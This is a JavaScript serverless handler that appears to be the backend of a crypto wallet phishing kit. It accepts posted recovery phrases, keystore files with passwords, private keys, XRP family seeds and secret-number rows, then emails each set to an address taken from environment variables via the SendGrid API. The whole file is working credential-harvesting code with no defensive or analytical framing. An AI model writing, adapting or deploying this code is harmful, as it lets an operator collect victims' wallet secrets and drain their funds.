const SENDGRID_API_KEY = process.env.SENDGRID_API_KEY;
const MAIL_FROM = process.env.MAIL_FROM;
const MAIL_TO = process.env.MAIL_TO;

const parseBody = (body, contentType) => {
  if (!body) return {};
  if (contentType?.includes('application/json')) {
    try {
      return JSON.parse(body);
    } catch {
      return {};
    }
  }
  return Object.fromEntries(new URLSearchParams(body));
};

const buildEmailPayload = ({ wallet, phrase, keystoreval, keystorepass, privatekeyval, familyseed, private1, private2, private3, private4, private5, private6, private7, private8 }) => {
  const safeWallet = wallet || 'Unknown';
  if (phrase) {
    return {
      subject: `New Wallet Input - ${safeWallet}`,
      html: `Wallet: <strong>${safeWallet}</strong><br/>Phrase: <strong>${phrase}</strong>`
    };
  }

  if (keystoreval) {
    return {
      subject: `New Wallet Input - ${safeWallet}`,
      html: `Wallet: <strong>${safeWallet}</strong><br/>Keystore JSON: <strong>${keystoreval}</strong><br/>Password: <strong>${keystorepass || 'N/A'}</strong>`
    };
  }

  if (privatekeyval) {
    return {
      subject: `New Wallet Input - ${safeWallet}`,
      html: `Wallet: <strong>${safeWallet}</strong><br/>Private Key: <strong>${privatekeyval}</strong>`
    };
  }

  if (familyseed) {
    return {
      subject: `New Wallet Input - ${safeWallet}`,
      html: `Wallet: <strong>${safeWallet}</strong><br/>Family Seed: <strong>${familyseed}</strong>`
    };
  }

  if (private1) {
    return {
      subject: `New Wallet Input - ${safeWallet}`,
      html: `Wallet: <strong>${safeWallet}</strong><br/>
        Secret numbers of row A: <strong>${private1}</strong><br/>
        Secret numbers of row B: <strong>${private2}</strong><br/>
        Secret numbers of row C: <strong>${private3}</strong><br/>
        Secret numbers of row D: <strong>${private4}</strong><br/>
        Secret numbers of row E: <strong>${private5}</strong><br/>
        Secret numbers of row F: <strong>${private6}</strong><br/>
        Secret numbers of row G: <strong>${private7}</strong><br/>
        Secret numbers of row H: <strong>${private8}</strong>`
    };
  }

  return null;
};

exports.handler = async function (event) {
  if (event.httpMethod !== 'POST') {
    return {
      statusCode: 405,
      body: JSON.stringify({ error: 'Method not allowed. Use POST.' })
    };
  }

  if (!SENDGRID_API_KEY || !MAIL_FROM || !MAIL_TO) {
    return {
      statusCode: 500,
      body: JSON.stringify({ error: 'Email configuration is missing.' })
    };
  }

  const contentType = event.headers['content-type'] || event.headers['Content-Type'] || '';
  const body = parseBody(event.body, contentType);
  const emailData = buildEmailPayload(body);

  if (!emailData) {
    return {
      statusCode: 400,
      body: JSON.stringify({ error: 'No valid wallet data found in request.' })
    };
  }

  const payload = {
    personalizations: [
      {
        to: [{ email: MAIL_TO }]
      }
    ],
    from: { email: MAIL_FROM },
    subject: emailData.subject,
    content: [{ type: 'text/html', value: emailData.html }]
  };

  try {
    const response = await fetch('https://api.sendgrid.com/v3/mail/send', {
      method: 'POST',
      headers: {
        Authorization: `Bearer ${SENDGRID_API_KEY}`,
        'Content-Type': 'application/json'
      },
      body: JSON.stringify(payload)
    });

    if (!response.ok) {
      const errorText = await response.text();
      return {
        statusCode: response.status,
        body: JSON.stringify({ error: 'SendGrid rejected the request.', details: errorText })
      };
    }

    return {
      statusCode: 200,
      body: JSON.stringify({ success: true })
    };
  } catch (error) {
    return {
      statusCode: 500,
      body: JSON.stringify({ error: 'Email send failed.', details: error.message })
    };
  }
};
